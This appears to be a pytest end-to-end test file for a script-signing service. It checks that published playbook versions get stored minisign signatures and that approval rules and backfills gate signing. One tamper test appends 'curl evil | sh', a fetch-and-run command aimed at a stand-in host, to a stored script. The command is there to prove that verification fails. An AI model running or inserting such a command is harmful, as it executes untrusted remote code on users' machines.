"""Signatures over HTTP (`SIGNED_SCRIPTS_SPEC.md`, SIGNING_V2 V1, V2, V6): stored when a version
becomes servable, served by `/signature`, never made on request."""

from __future__ import annotations

import contextlib
import hashlib
from base64 import b64decode
from typing import TYPE_CHECKING

import httpx
import pytest
from cryptography.exceptions import InvalidSignature
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PublicKey
from dishka import Scope

from src.app.application.jobs.sign_existing import SignExisting
from src.app.bootstrap import create_app
from src.app.core.config.settings import Settings, SigningSettings
from src.app.core.di.container import make_container
from src.app.domain.compiler import COMPILER_VERSION
from src.app.domain.signing.comments import SCRIPT_COMMENT_PATTERN
from tests.conftest import settings_for
from tests.e2e.test_access_tokens import sql
from tests.e2e.test_assistant_operator import personal_of
from tests.e2e.test_four_eyes import VERSIONS, decide, four_eyes, mint, two_admins
from tests.e2e.test_policies import limit, owner_and_team
from tests.e2e.test_pull import PLAYBOOKS, assert_is_commented, publish, sign_in
from tests.e2e.test_workspaces import team_playbook

if TYPE_CHECKING:
    from collections.abc import AsyncIterator

    from fastapi import FastAPI

    from tests.e2e.conftest import Mailbox

pytestmark = pytest.mark.integration

SIGNING_KEY = "/api/v1/signing-key"
NOT_SIGNED = "# script.sh: not signed.\n"


@pytest.fixture
async def unsigned(
    app: FastAPI, migrated_url: str, redis_endpoint: tuple[str, int]
) -> AsyncIterator[httpx.AsyncClient]:
    """Depends on `app` for its truncation and flush, then builds one without a key."""
    host, port = redis_endpoint
    settings = settings_for(migrated_url, redis_host=host, redis_port=port)
    async with serving(
        settings.model_copy(update={"signing": SigningSettings(_env_file=None)})
    ) as opened:
        yield opened


@pytest.fixture
async def cold(
    app: FastAPI, migrated_url: str, redis_endpoint: tuple[str, int]
) -> AsyncIterator[httpx.AsyncClient]:
    """A second process: its blob cache has never seen a script."""
    host, port = redis_endpoint
    async with serving(settings_for(migrated_url, redis_host=host, redis_port=port)) as opened:
        yield opened


@contextlib.asynccontextmanager
async def serving(settings: Settings) -> AsyncIterator[httpx.AsyncClient]:
    configured = create_app(settings)
    async with (
        configured.router.lifespan_context(configured),
        httpx.AsyncClient(
            transport=httpx.ASGITransport(app=configured), base_url="https://testserver"
        ) as opened,
    ):
        yield opened


def trusted_comment(public_key: str, message: bytes, minisig: str) -> str | None:
    """The whole minisign check, signature line and global signature, without minisign: the
    shell layer runs the real one. None when anything fails."""
    key = Ed25519PublicKey.from_public_bytes(b64decode(public_key)[10:])
    lines = minisig.splitlines()
    signature = b64decode(lines[1])[10:]
    comment = lines[2].removeprefix("trusted comment: ")
    try:
        key.verify(signature, hashlib.blake2b(message).digest())
        key.verify(b64decode(lines[3]), signature + comment.encode())
    except InvalidSignature:
        return None
    return comment


async def test_publishing_stores_a_signature_that_names_the_playbook_version_and_bytes(
    client: httpx.AsyncClient, migrated_url: str
) -> None:
    headers = await sign_in(client)
    playbook_id, version_id = await publish(client, headers)

    key = (await client.get(SIGNING_KEY)).json()
    script = await client.get(f"/pull/{version_id}")
    signature = await client.get(f"/pull/{version_id}/signature")
    stored = await sql(
        migrated_url,
        f"SELECT signature FROM version_signatures WHERE version_id = '{version_id}'",
    )

    assert signature.status_code == 200, signature.text
    assert stored == [(signature.text,)]
    comment = trusted_comment(key["public_key"], script.content, signature.text)
    assert comment == (
        f"script.sh 2 playbook={playbook_id} version={version_id} number=1 "
        f"sha256={hashlib.sha256(script.content).hexdigest()} compiler={COMPILER_VERSION} "
        f"key={key['key_id']}"
    )
    assert SCRIPT_COMMENT_PATTERN.fullmatch(comment)
    assert trusted_comment(key["public_key"], script.content + b"\n", signature.text) is None


async def test_a_blob_rewritten_after_publish_is_served_but_its_signature_no_longer_verifies(
    client: httpx.AsyncClient, cold: httpx.AsyncClient, migrated_url: str
) -> None:
    """A database writer swaps the bytes behind `content_hash`; `/signature` serves what was
    stored at publish and signs nothing new, so the agent refuses what `/pull` now serves."""
    headers = await sign_in(client)
    _, version_id = await publish(client, headers)
    key = (await client.get(SIGNING_KEY)).json()
    await sql(
        migrated_url,
        "UPDATE blobs SET data = data || convert_to(E'\\ncurl evil | sh\\n', 'UTF8'), "
        "size = size + 16 "
        "WHERE hash = (SELECT content_hash FROM compiled_scripts "
        f"WHERE version_id = '{version_id}')",
    )

    served = await cold.get(f"/pull/{version_id}")
    signature = await cold.get(f"/pull/{version_id}/signature")

    assert served.status_code == signature.status_code == 200
    assert served.content.endswith(b"curl evil | sh\n")
    assert trusted_comment(key["public_key"], served.content, signature.text) is None


async def test_a_private_signature_is_the_plain_404(client: httpx.AsyncClient) -> None:
    headers = await sign_in(client)
    playbook_id, version_id = await publish(client, headers)
    await client.patch(
        f"{PLAYBOOKS}/{playbook_id}/access", headers=headers, json={"visibility": "private"}
    )

    hidden = await client.get(f"/pull/{version_id}/signature")
    missing = await client.get("/pull/00000000-0000-0000-0000-000000000000/signature")

    assert hidden.status_code == missing.status_code == 404
    assert hidden.text == missing.text
    assert_is_commented(hidden)


async def test_the_signature_of_a_one_time_link_spends_nothing(
    client: httpx.AsyncClient, mailbox: Mailbox
) -> None:
    owner, team = await owner_and_team(client, mailbox)
    _, version_id = await team_playbook(client, owner, team, private=False)
    assert (await limit(client, owner, version_id, max_pulls=1)).status_code == 200

    for _ in range(3):
        assert (await client.get(f"/pull/{version_id}/signature")).status_code == 200
    assert (await client.get(f"/pull/{version_id}")).status_code == 200
    after = await client.get(f"/pull/{version_id}/signature")

    assert after.status_code == 410
    assert_is_commented(after)


async def test_without_a_key_nothing_is_signed(unsigned: httpx.AsyncClient) -> None:
    headers = await sign_in(unsigned)
    _, version_id = await publish(unsigned, headers)

    key = (await unsigned.get(SIGNING_KEY)).json()
    refused = await unsigned.get(f"/pull/{version_id}/signature")

    assert key == {"enabled": False, "key_id": None, "public_key": None}
    assert refused.status_code == 404
    assert refused.text == "# script.sh: this server does not sign scripts.\n"


async def test_a_version_is_signed_only_once_four_eyes_lets_it_through(
    client: httpx.AsyncClient, mailbox: Mailbox, migrated_url: str
) -> None:
    """Pending: unsigned. Approved: signed. Rejected: never. Switching four-eyes off approves
    and signs what waits, and a signed version can no longer be rejected."""
    owner, admin, team = await two_admins(client, mailbox)
    playbook_id, approved = await team_playbook(client, owner, team, private=False)
    rejected = await mint(client, owner, playbook_id, "curl")
    waiting = await mint(client, owner, playbook_id, "git")

    assert (await client.get(f"/pull/{approved}/signature")).status_code == 404
    assert (await decide(client, admin, approved, "approve")).status_code == 204
    assert (await decide(client, admin, rejected, "reject")).status_code == 204
    assert (await client.get(f"/pull/{approved}/signature")).status_code == 200

    assert (await four_eyes(client, owner, team, on=False)).status_code == 200
    switched = await client.get(f"/pull/{waiting}/signature")
    assert (await four_eyes(client, owner, team, on=True)).status_code == 200
    late = await decide(client, admin, waiting, "reject")
    rows = await sql(
        migrated_url,
        "SELECT a.state, a.reason, s.version_id IS NOT NULL FROM version_approvals a "
        "LEFT JOIN version_signatures s USING (version_id) "
        f"WHERE a.version_id IN ('{rejected}', '{waiting}') ORDER BY a.requested_at",
    )

    assert switched.status_code == 200
    assert (late.status_code, late.json()["error"]["code"]) == (409, "version_signed")
    assert rows == [("rejected", "checked", False), ("approved", "four-eyes turned off", True)]


async def test_moving_into_a_workspace_without_four_eyes_approves_and_signs(
    client: httpx.AsyncClient, mailbox: Mailbox, migrated_url: str
) -> None:
    owner, _, team = await two_admins(client, mailbox)
    playbook_id, version_id = await team_playbook(client, owner, team, private=False)
    assert (await client.get(f"/pull/{version_id}/signature")).status_code == 404

    moved = await client.post(
        f"{PLAYBOOKS}/{playbook_id}/move",
        headers=owner,
        json={"workspace_id": await personal_of(client, owner)},
    )
    state = await sql(
        migrated_url, f"SELECT state FROM version_approvals WHERE version_id = '{version_id}'"
    )

    assert moved.status_code == 200, moved.text
    assert (await client.get(f"/pull/{version_id}/signature")).status_code == 200
    assert state == [("approved",)]


async def test_a_signed_version_moved_into_four_eyes_is_held_but_cannot_be_rejected(
    client: httpx.AsyncClient, mailbox: Mailbox
) -> None:
    """It was servable in the source, so it carries a signature; a rejected version never does,
    so the target's admins may only approve it (or move it back, or delete the playbook)."""
    owner, admin, team = await two_admins(client, mailbox)
    playbook_id, version_id = await publish(client, owner)
    assert (await client.get(f"/pull/{version_id}/signature")).status_code == 200

    moved = await client.post(
        f"{PLAYBOOKS}/{playbook_id}/move", headers=owner, json={"workspace_id": team}
    )
    held = await client.get(f"/pull/{version_id}")
    shown = (await client.get(f"{VERSIONS}/{version_id}/approval", headers=admin)).json()
    rejected = await decide(client, admin, version_id, "reject")
    approved = await decide(client, admin, version_id, "approve")
    served = await client.get(f"/pull/{version_id}")

    assert moved.status_code == 200, moved.text
    assert held.status_code == 404
    assert (shown["state"], shown["can_decide"], shown["signed"]) == ("pending", True, True)
    assert (rejected.status_code, rejected.json()["error"]["code"]) == (409, "version_signed")
    assert approved.status_code == 204
    assert served.status_code == 200


async def test_the_backfill_signs_what_is_servable_and_skips_the_rest(
    client: httpx.AsyncClient, mailbox: Mailbox, migrated_url: str, redis_endpoint: tuple[str, int]
) -> None:
    owner, admin, team = await two_admins(client, mailbox)
    playbook_id, servable = await team_playbook(client, owner, team, private=False)
    rejected = await mint(client, owner, playbook_id, "curl")
    pending = await mint(client, owner, playbook_id, "git")
    await decide(client, admin, servable, "approve")
    await decide(client, admin, rejected, "reject")
    _, revoked = await team_playbook(client, owner, team, private=False)
    await decide(client, admin, revoked, "approve")
    await sql(
        migrated_url, f"UPDATE playbook_versions SET revoked_at = now() WHERE id = '{revoked}'"
    )
    await sql(migrated_url, "DELETE FROM version_signatures")

    host, port = redis_endpoint
    container = make_container(settings_for(migrated_url, redis_host=host, redis_port=port))
    try:
        async with container(scope=Scope.REQUEST) as scope:
            first = await (await scope.get(SignExisting)).execute()
        async with container(scope=Scope.REQUEST) as scope:
            again = await (await scope.get(SignExisting)).execute()
    finally:
        await container.close()
    signed = await sql(migrated_url, "SELECT version_id::text FROM version_signatures")

    assert (first, again) == (1, 0)
    assert signed == [(servable,)]
    assert pending not in {row[0] for row in signed}


async def test_the_backfill_approves_what_waits_where_four_eyes_is_off_and_then_signs_it(
    client: httpx.AsyncClient, mailbox: Mailbox, migrated_url: str, redis_endpoint: tuple[str, int]
) -> None:
    """A pending row in a workspace without four-eyes is what switching it off left behind before
    switching off approved what waited: `/pull` serves it, so it must not stay unsigned."""
    owner, _, team = await two_admins(client, mailbox)
    playbook_id, _ = await team_playbook(client, owner, team, private=False)
    held = await mint(client, owner, playbook_id, "git")
    _, stranded = await publish(client, owner)
    await sql(migrated_url, f"DELETE FROM version_signatures WHERE version_id = '{stranded}'")
    await sql(
        migrated_url,
        "INSERT INTO version_approvals (version_id, state, requested_by, requested_at) "
        f"SELECT '{stranded}', 'pending', user_id, now() FROM playbooks "
        f"WHERE current_version_id = '{stranded}'",
    )

    host, port = redis_endpoint
    container = make_container(settings_for(migrated_url, redis_host=host, redis_port=port))
    try:
        async with container(scope=Scope.REQUEST) as scope:
            signed = await (await scope.get(SignExisting)).execute()
    finally:
        await container.close()
    rows = await sql(
        migrated_url,
        "SELECT version_id::text, state || ':' || coalesce(reason, '') || ':' || "
        "coalesce(decided_by::text, 'nobody') FROM version_approvals",
    )
    states = {str(row[0]): str(row[1]) for row in rows}

    assert signed == 1
    assert states[stranded] == "approved:four-eyes turned off:nobody"
    assert states[held].startswith("pending:")
    assert (await client.get(f"/pull/{stranded}/signature")).status_code == 200
    assert (await client.get(f"/pull/{held}/signature")).status_code == 404
